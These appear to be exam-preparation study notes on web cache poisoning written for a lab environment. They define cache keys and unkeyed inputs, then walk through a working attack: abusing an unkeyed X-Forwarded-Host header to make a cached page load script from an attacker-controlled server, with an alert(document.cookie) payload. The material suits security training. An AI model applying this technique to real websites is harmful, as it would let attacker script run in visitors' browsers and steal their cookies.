# Web Cache Poisoning

Cache Keys

Caches identify equivalent requests by comparing a predefined subset of the request's components, known collectively as the "cache key". 

this would contain the request line and `Host` header.

If an app uses **unkeyed input** (e.g., `X-Forwarded-Host`) in a response and the response is **cacheable**, you can poison the cache.

- **Cache Key:** The set of inputs the cache uses to identify a request (usually Method, Host, Path, Query String).
- **Unkeyed Input:** Any input (header, cookie, parameter) that affects the response but is **not** part of the cache key.

### **The Exploitation Flow (Exam Steps)**

**Step 1: Find the Unkeyed Header**

1. In Burp, capture the `GET /` home page request → Send to **Repeater**.
2. Add a cache buster: `?cb=1234`.
3. Add the header: `X-Forwarded-Host: example.com`.
4. Send → Check response for `example.com` inside a `<script src>` URL (e.g., `https://example.com/resources/js/tracking.js`).
5. Send again → Confirm `X-Cache: hit`. *(This means the response is cached and the header is unkeyed).*

**Step 2: Prepare the Exploit Server**

1. Go to the Exploit Server.
2. Set the **File Name** to match the path: `/resources/js/tracking.js`.
3. In the **Body**, enter the payload: `alert(document.cookie)` (or `alert(1)`).
4. Click **Store**.

**Step 3: Poison the Cache**

1. Go back to Repeater.
2. **Remove** the `?cb=1234` cache buster.
3. Set the header: `X-Forwarded-Host: YOUR-EXPLOIT-SERVER-ID.exploit-server.net`.
4. Send the request. Keep replaying until the response reflects your exploit server URL and has `X-Cache: hit`.

**Step 4: Trigger the Victim**

1. Load the poisoned URL in the browser to test. Check that `alert()` fires. *(Must happen before the cache expires).*
2. If the lab isn't solved, keep sending the poison request every few seconds until the victim loads it.
